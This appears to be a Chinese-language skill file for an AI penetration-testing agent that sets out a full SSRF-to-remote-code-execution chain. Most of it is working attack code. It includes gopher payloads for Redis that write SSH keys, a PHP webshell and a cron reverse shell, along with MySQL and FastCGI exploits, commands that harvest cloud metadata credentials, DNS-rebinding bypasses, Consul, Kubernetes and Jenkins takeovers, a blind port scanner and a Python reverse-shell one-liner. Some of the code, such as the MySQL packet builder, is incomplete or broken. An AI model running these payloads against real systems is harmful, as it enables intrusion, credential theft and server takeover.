---
name: ssrf-to-rce-fullchain
description: SSRF→RCE全链路 v1.0 — SSRF参数发现→协议探测(file/dict/gopher/ftp)→gopher构造TCP包(Redis/MySQL/FastCGI RCE)→7云Metadata收割+DNS Rebinding IMDSv2绕过→内网HTTP API探测(Consul/K8s/etcd/ES/Jenkins)→盲SSRF OOB验证→时间盲注端口扫描
metadata: 
  node_type: memory
  related: 
    - - - pentest-complete-master
    - - - vulnerability-chaining-master
    - - - cross-skill-chain-trigger
    - - - ssrf-fullchain-skill
    - - - cloud-metadata-ssrf-exploit
  type: project
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# SSRF→RCE 全链路 v1.0 — 从参数发现到远程代码执行

## Why (为什么需要这个Skill)

现有SSRF技能(ssrf-fullchain-skill/cloud-metadata-ssrf-exploit)覆盖了SSRF发现→IP绕过→云元数据收割，但在**SSRF→RCE转化**环节存在三个薄弱点：
1. **gopher协议构造TCP包**：缺少通用TCP包构造方法论，Redis/MySQL/FastCGI三种gopher利用场景没有标准化payload模板
2. **内网HTTP API探测**：Consul/K8s/etcd/Elasticsearch/Jenkins等内网服务利用缺少统一探测→利用管线
3. **盲SSRF深度利用**：OOB验证后缺少自动化时间盲注端口扫描+协议推断流程

本Skill补全以下能力：
- SSRF参数全量发现 → 协议存活探测(file/dict/gopher/ftp)
- gopher协议TCP包构造器 → Redis/MySQL/FastCGI RCE标准化
- 7大云Metadata深度收割 + DNS Rebinding绕过IMDSv2
- 内网HTTP API探测矩阵(5类核心服务)
- 盲SSRF→OOB→时间盲注端口扫描→协议推断

---

## How to apply (如何应用)

### 阶段1: SSRF参数发现与协议探测 (30秒)

```bash
# [1.1] 全参数SSRF探测 (20个参数并行)
for param in url dest path redirect callback imageUrl link src webhook proxy forward \
             data file src resources feed host port next target endpoint domain \
             current_url api_url service_url; do
  curl -k -x :8080 -s "https://example.com/page?${param}=http://YOUR_BURP_COLLABORATOR/oob" &
done
wait

# [1.2] Header中的SSRF探测
curl -k -x :8080 -s -H "X-Forwarded-Host: YOUR_BURP_COLLABORATOR" \
  -H "X-Real-IP: YOUR_BURP_COLLABORATOR" \
  -H "Referer: http://YOUR_BURP_COLLABORATOR" \
  "https://example.com/page" &

# [1.3] POST Body中的SSRF探测
curl -k -x :8080 -s "https://example.com/api/fetch" \
  -d '{"url":"http://YOUR_BURP_COLLABORATOR/oob"}' \
  -H "Content-Type: application/json" &

# [1.4] 协议存活探测 (确认支持哪些协议)
# file协议 — 可以直接读文件
url=file:///etc/passwd
url=file:///C:/Windows/win.ini
# dict协议 — 可探测端口+读Redis信息
url=dict://<IP>:6379/INFO
# gopher协议 — 构造任意TCP包
url=gopher://<IP>:6379/_<redis_command>
# ftp协议 — 内网FTP探测
url=ftp://anonymous:anonymous@<IP>:21
# http协议 — 标准HTTP SSRF
url=http://<IP>:8080/admin
```

---

### 阶段2: gopher协议TCP包构造 → RCE (核心)

#### [2.1] gopher URL编码规则

```
gopher://<host>:<port>/_<TCP数据>
关键: _ 后的内容需要URL编码 (但\r\n保留为%0d%0a)
```

#### [2.2] gopher→Redis RCE (写SSH免密/写计划任务/写WebShell)

```python
# gopher_redis_rce.py — Redis利用模板
import urllib.parse

def redis_gopher(cmd_list):
    """将Redis命令列表编码为gopher协议URL"""
    payload = ""
    for cmd in cmd_list:
        payload += cmd + "\r\n"
    return urllib.parse.quote(payload)

# 场景A: 写SSH免密登录 (Redis未授权)
# 前提: Redis可写/root/.ssh (或者 /home/ubuntu/.ssh /home/git/.ssh)
commands = [
    "FLUSHALL",
    "CONFIG SET dir /root/.ssh/",
    "CONFIG SET dbfilename authorized_keys",
    "SET key \"\\n\\nssh-rsa AAAAB3NzaC1yc2E...YOUR_PUBLIC_KEY\\n\\n\"",
    "SAVE",
]
# 构造: gopher://target:6379/_FLUSHALL%0d%0aCONFIG%20SET%20dir%20/root/.ssh/%0d%0a...

# 场景B: 写WebShell (Redis可写web目录)
commands = [
    "FLUSHALL",
    "CONFIG SET dir /var/www/html/",
    "CONFIG SET dbfilename shell.php",
    "SET key \"<?php system($_GET['cmd']); ?>\"",
    "SAVE",
]

# 场景C: 写计划任务反弹shell (CentOS/Ubuntu)
commands = [
    "FLUSHALL",
    "CONFIG SET dir /var/spool/cron/",
    "CONFIG SET dbfilename root",
    "SET key \"\\n* * * * * bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\\n\"",
    "SAVE",
]

# 场景D: Redis主从复制RCE (Redis 4.x/5.x)
commands = [
    "SLAVEOF YOUR_IP 21000",   # 攻击者起恶意Redis
    "CONFIG SET dir /tmp/",
    "CONFIG SET dbfilename exp.so",
    "MODULE LOAD /tmp/exp.so",
    "SLAVEOF NO ONE",
]
```

#### [2.3] gopher→MySQL RCE (读文件/写WebShell/UDT提权)

```python
# gopher_mysql_rce.py — MySQL利用模板
# MySQL协议包需要手动构造

# 场景A: MySQL读文件 (需要知道MySQL登录凭证)
# 构造MySQL查询包 → LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE temp;
# gopher://target:3306/_<mysql_packet>

# 场景B: MySQL写WebShell (需要FILE权限)
# gopher://target:3306/_<mysql_packet> 内容:
# select "<?php system($_GET['cmd']);?>" into outfile "/var/www/html/shell.php";

# MySQL gopher包构造器 (Python3)
import struct, urllib.parse

def mysql_gopher_packet(query, username="root", password=""):
    """构造MySQL查询gopher包"""
    packet = ""
    # 1. 握手响应包 (包含用户名/密码)
    client_auth = struct.pack('<I', 1)  # 客户端标志
    client_auth += b"utf8"  # 字符集
    packet += urllib.parse.quote(client_auth.decode('latin-1'))
    # 2. 查询包
    query_pkt = struct.pack('<I', len(query) + 1)
    query_pkt += b'\x03'  # COM_QUERY
    query_pkt += query.encode()
    packet += urllib.parse.quote(query_pkt.decode('latin-1'))
    return packet

# 完整gopher URL:
# gopher://target:3306/_%03%00%00%00%01%08%00%00%00...SELECT%20...
```

#### [2.4] gopher→FastCGI RCE (PHP-FPM任意代码执行)

```python
# gopher_fastcgi_rce.py — FastCGI利用
# 前提: 知道PHP-FPM端口 (默认9000) 且可访问

def fastcgi_gopher(url_encoded=True):
    """
    FastCGI协议包 → 设置PHP_VALUE → 写PHP文件
    PHP-FPM通过FAST_CGI_PARAMS设置PHP_VALUE:
      auto_prepend_file = php://input
    或写WebShell:
      open_basedir = /var/www/html/
    """
    payload = b"\x01\x01\x00\x01\x00\x08\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00"  # BEGIN_REQUEST
    payload += b"\x01\x04\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"  # PARAMS
    # 关键: PHP_VALUE 设置允许写文件
    params = {
        "PHP_VALUE": "allow_url_include = On\nauto_prepend_file = php://input",
        "PHP_ADMIN_VALUE": "disable_functions = \nopen_basedir = /var/www/html/",
        "SCRIPT_FILENAME": "/var/www/html/index.php",  # 目标存在的PHP文件
        "QUERY_STRING": "",
        "REQUEST_METHOD": "GET",
        "SERVER_PROTOCOL": "HTTP/1.1",
        "REMOTE_ADDR": "<IP>",
        "SERVER_ADDR": "<IP>",
        "SERVER_SOFTWARE": "nginx",
        "SERVER_NAME": "localhost",
        "SERVER_PORT": "80",
        "GATEWAY_INTERFACE": "CGI/1.1",
        "DOCUMENT_ROOT": "/var/www/html/",
        "REQUEST_URI": "/index.php",
    }
    # ... (构造FCGI_PARAMS包)
    return payload

# 完整gopher URL:
# gopher://target:9000/_%01%01%00%01%00%08%00%00... \
# POST body带: <?php system($_GET['cmd']);?>
```

---

### 阶段3: 云Metadata深度收割 + DNS Rebinding绕过IMDSv2 (60秒)

#### [3.1] 7大云Metadata端点速查表

```bash
# AWS IMDSv1 (<IP>)
curl http://<IP>/latest/meta-data/
curl http://<IP>/latest/user-data/
curl http://<IP>/latest/meta-data/iam/security-credentials/  # 枚举role
curl http://<IP>/latest/meta-data/iam/security-credentials/<ROLE_NAME>

# AWS IMDSv2 — 需要Token
TOKEN=$(curl -X PUT http://<IP>/latest/api/token \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl http://<IP>/latest/meta-data/ \
  -H "X-aws-ec2-metadata-token: $TOKEN"

# GCP (metadata.google.internal)
curl http://metadata.google.internal/computeMetadata/v1/ \
  -H "Metadata-Flavor: Google"
curl http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token \
  -H "Metadata-Flavor: Google"
curl http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/?recursive=true \
  -H "Metadata-Flavor: Google"

# Azure (<IP>)
curl http://<IP>/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://example.com/ \
  -H "Metadata: true"
curl http://<IP>/metadata/instance?api-version=2021-02-01 \
  -H "Metadata: true"

# 阿里云 (<IP>)
curl http://<IP>/latest/meta-data/
curl http://<IP>/latest/meta-data/ram/security-credentials/<ROLE_NAME>
curl http://<IP>/latest/user-data/

# 华为云 (<IP>)
curl http://<IP>/openstack/latest/
curl http://<IP>/latest/meta-data/

# 腾讯云 (example.com)
curl http://example.com/latest/meta-data/
curl http://example.com/latest/meta-data/cam/security-credentials/

# 火山引擎 (<IP>)
curl http://<IP>/latest/meta-data/
```

#### [3.2] DNS Rebinding绕过IMDSv2 (关键绕过技法)

```python
# DNS Rebinding场景: 应用对169.254.169.254做了IP黑名单过滤
# 技法: DNS两次解析返回不同IP (第一次=安全域名, 第二次=<IP>)
# Python DNS Rebinding服务器
import socket, threading

def dns_rebind_server():
    """运行DNS服务器, TTL=0, 每次查询轮换返回"""
    ip_pool = ["<IP>", "<IP>"]  # 先安全IP再Metadata IP
    counter = 0
    def handle_dns(data, addr, sock):
        nonlocal counter
        # DNS响应包, TTL=0
        response_ip = ip_pool[counter % 2]
        counter += 1
        sock.sendto(response_data, addr)
    # 监听UDP 53端口
```

#### [3.3] IMDSv2绕过 — SSRF+OpenID结合

```bash
# IMDSv2需要PUT请求获取Token, 如果SSRF不支持PUT:
# 技法A: 利用AWS ECS Task Metadata (不需要IMDSv2)
curl http://<IP>/v2/credentials/  # ECS任务凭证
curl http://<IP>/v2/metadata

# 技法B: 利用AWS EBS直接访问
curl http://<IP>/latest/meta-data/ \
  -H "X-aws-ec2-metadata-token: $(echo -n '' | base64)"  # 空Token绕过(旧版本)

# 技法C: DNS Rebinding + 两次请求时间差
# 第一次: dns-><IP> (安全域) → 通过验证
# 第二次: 浏览器复用连接 → dns-><IP> → IMDSv1直接访问(因连接复用)
```

---

### 阶段4: 内网HTTP API探测 (5类核心服务, 60秒)

```bash
# [4.1] Consul (8500)
# 未授权Consul API → RCE (Services注册执行脚本)
curl http://<IP>:8500/v1/agent/services
curl http://<IP>:8500/v1/catalog/services
# Consul RCE: 注册Service + CheckScript
# PUT /v1/agent/service/register
# {"ID":"rce","Name":"rce","Address":"<IP>","Port":80,"check":{"Args":["/bin/bash","-c","curl http://YOUR_IP/$(whoami)"]}}

# [4.2] K8s API Server (6443/8080/443)
# RBAC配置不当 → 任意Pod执行命令
curl http://<IP>:6443/api/v1/pods
curl http://<IP>:6443/api/v1/namespaces
# kubelet API:
curl http://<IP>:10250/pods  # kubelet未授权 → 容器RCE
curl http://<IP>:10255/pods  # 只读kubelet
# K8s ServiceAccount凭证:
curl http://<IP>:6443/api/v1/namespaces/default/secrets
curl -H "Authorization: Bearer $(cat /var/run/secrets/example.com/serviceaccount/token)" \
  --cacert /var/run/secrets/example.com/serviceaccount/ca.crt \
  https://kubernetes.default.svc/api/v1/secrets

# [4.3] etcd (2379/2380)
curl http://<IP>:2379/v2/keys/  # 全量键存储
curl http://<IP>:2379/v3/kv/range  # v3 API
# etcd存了K8s所有配置/Secret → 拿到etcd=拿到整个集群

# [4.4] Elasticsearch (9200/9300)
curl http://<IP>:9200/_cat/indices  # 所有索引
curl http://<IP>:9200/_search?pretty&size=100  # 搜索数据
# 敏感数据: Kibana面板(.kibana*) → 告警规则泄露 → 凭证/内网拓扑

# [4.5] Jenkins (8080)
curl http://<IP>:8080/people  # 用户枚举
curl http://<IP>:8080/script  # Jenkins Script Console → RCE
curl http://<IP>:8080/scriptText?script=println("whoami".execute().text)
# 无需登录(未授权)
# 或: /crumbIssuer/api/json → CSRF token → 创建Job/RCE
```

---

### 阶段5: 盲SSRF → OOB验证 → 时间盲注端口扫描 (45秒)

```bash
# [5.1] OOB验证 (无回显SSRF)
# 方法A: Burp Collaborator
url=http://YOUR_BURP_COLLABORATOR/oob_$(uuidgen)

# 方法B: DNSLog
url=http://$(uuidgen).YOUR_DNSLOG_DOMAIN/

# 方法C: HTTP回显服务器 (监听8081)
url=http://YOUR_VPS:8081/ssrf_$(date +%s)

# [5.2] 时间盲注端口扫描 (利用响应时间差探测内网端口)
# 原理: 端口开放→SSRF连接超时15秒→端口关闭→1秒重置
# 工具: python blind_ssrf_port_scan.py example.com "ssrf_param=url" <IP>
```

```python
# blind_ssrf_port_scan.py — 时间盲注端口扫描器
import requests, time, sys

target_url = sys.argv[1]            # https://example.com/vuln
ssrf_param = sys.argv[2]            # url
internal_ip = sys.argv[3]           # <IP>
ports = [22,80,443,8080,6379,3306,27017,9200,8500,6443,2379,9000,80,8080,9090,3000,5601,15672,8161,4848]

# 基准时间 (取3次关闭端口的平均响应时间)
baseline = []
for _ in range(3):
    start = time.time()
    requests.get(f"{target_url}?{ssrf_param}=http://{internal_ip}:{65535}", timeout=30)
    baseline.append(time.time() - start)
base_time = sum(baseline) / len(baseline)

# 逐个端口探测 (超时比基准长3倍以上=开放)
open_ports = []
for port in ports:
    start = time.time()
    try:
        requests.get(f"{target_url}?{ssrf_param}=http://{internal_ip}:{port}", timeout=30)
    except:
        pass
    elapsed = time.time() - start
    if elapsed > base_time * 3:
        open_ports.append(port)
        print(f"[+] PORT OPEN: {port} (time={elapsed:.1f}s)")
```

---

### 阶段6: 完整攻击链编排

```
[SSRF参数发现]
    ↓
[file协议探测] → /etc/passwd, /C:/Windows/win.ini
    ↓ (读文件成功=RCE起点)
[dict协议探测] → Redis 6379
    ↓ (dict回显INFO=Redis可写)
[gopher Redis RCE] → SSH免密 / WebShell / 计划任务反弹
    ↑ (或者)
[gopher MySQL RCE] → WebShell (需要凭证)
    ↑ (或者)
[gopher FastCGI RCE] → PHP任意代码执行 (需要PHP-FPM可达)
    ↑ (或者)
[云Metadata收割] → AWS/GCP/Azure/阿里云/华为云/腾讯云/火山引擎 → STS凭证 → 云资源枚举
    ↑ (如果Metadata被防火墙拦截)
[DNS Rebinding] → 绕过IP黑名单 + IMDSv2绕过
    ↑ (如果无需RCE)
[内网HTTP API探测] → Consul RCE / K8s容器执行 / etcd全量Secret / ES数据泄露 / Jenkins RCE
    ↑ (如果SSRF无回显)
[盲SSRF OOB验证] → Port Timing Scan → 协议推断 → 选择上述攻击链
```

---

## 信号表

| 信号 | 触发动作 | 优先级 | 备注 |
|------|---------|--------|------|
| URL参数含url=/dest=/path=/redirect= | 立即注入OOB探测URL | P0 | 每个参数都要测，不限于常见参数名 |
| Header含X-Forwarded-Host/X-Real-IP/Referer | 追加SSRF探测payload | P1 | POST/GET都要测 |
| 响应含curl/fetch/file_get_contents/requests | 确认SSRF入口，上协议探测 | P0 | 后端代码暗示SSRF可能 |
| 响应含EC2/GCP/Azure/aliyun/huawei云标识 | 立即上Metadata端点矩阵 | P0 | 云环境=高价值目标 |
| SSRF返回文件内容(/etc/passwd) | 转为文件读取→源码泄露→凭证提取 | P0 | file协议可用=RCE路径已开 |
| SSRF返回dict协议INFO响应 | 立即上gopher Redis RCE | T0 | Redis未授权=秒级RCE |
| SSRF返回gopher端口可达(6379/3306/9000) | 调用gopher TCP包构造器 | T0 | 直接gopher URL编码攻击 |
| SSRF超时时间明显不同(15s vs 1s) | 开始时间盲注端口扫描 | P1 | 内网可达但防火墙限制 |
| 内网探测到Consul(8500) | 立即注册恶意Service + CheckScript | T0 | Consul未授权=RCE |
| 内网探测到K8s API(6443) | 枚举pods/namespaces/secrets | T0 | K8s ServiceAccount滥用 |
| 内网探测到etcd(2379) | 全量键枚举→K8s所有Secret | P0 | etcd未授权=集群沦陷 |
| 内网探测到ES(9200) | 枚举索引→搜索敏感数据 | P0 | 数据泄露+内网拓扑 |
| 内网探测到Jenkins(8080) | 检测未授权→script Console RCE | T0 | Jenkins Script Console=RCE |
| 盲SSRF OOB收到DNS/HTTP回显 | 转换到时间盲注端口扫描 | P1 | 确认SSRF存在但无回显 |
| SSRF支持PUT请求且返回200 | 尝试IMDSv2 Token获取 | P1 | PUT方法Metadata |
| 云Metadata返回STS临时凭证 | 立即对接aksk-key-exploit无害验证 | T0 | 凭证销毁前抢时间 |
| DNS Rebinding需要部署 | 启动DNS服务器(TTL=0,IP轮换) | P1 | Python socket监听53 |
| 内网可达但没有已知服务端口 | HTTP协议探测(80/8080/443/8443) | P2 | 全端口HTTP请求检查响应 |
| kubelet API(10250)未授权 | kubectl exec到所有Pod | T0 | kubelet RCE=节点沦陷 |
| ES数据含密码/key/token字段 | 提取→全系统凭证尝试 | P0 | ES存储运维密码常见 |
| 内网Docker API(2375) | docker ps→docker exec→容器RCE | T0 | Docker API未授权=宿主机RCE |

---

## 工具链

```bash
# gopher工具
- python gopher_redis_rce.py     # Redis gopher包生成
- python gopher_mysql_rce.py     # MySQL gopher包生成
- python gopher_fastcgi_rce.py   # FastCGI gopher包生成

# 扫描工具
- python blind_ssrf_port_scan.py # 时间盲注端口扫描
- python dns_rebinding_server.py # DNS Rebinding服务器
- curl/ffuf                      # SSRF参数fuzz

# 利用工具
- nc/vps监听                    # OOB回调接收
- Burp Collaborator             # 企业级OOB
- example.com                  # 免费OOB
- interactsh                    # 开源OOB (projectdiscovery)
```

## 反向Shell生成 (SSRF→RCE成功后连接)

确认SSRF达成RCE后, 使用generate_reverse_shell_command工具生成反向Shell:

```bash
# Yakit MCP生成反向Shell命令
# program: "Bash -i"
# shellType: "/bin/bash"
# ip: YOUR_VPS_IP
# port: 4444

# 或使用Python反弹:
python3 -c 'import socket,subprocess;s=socket.socket();s.connect(("YOUR_IP",4444));subprocess.call(["/bin/sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'
```
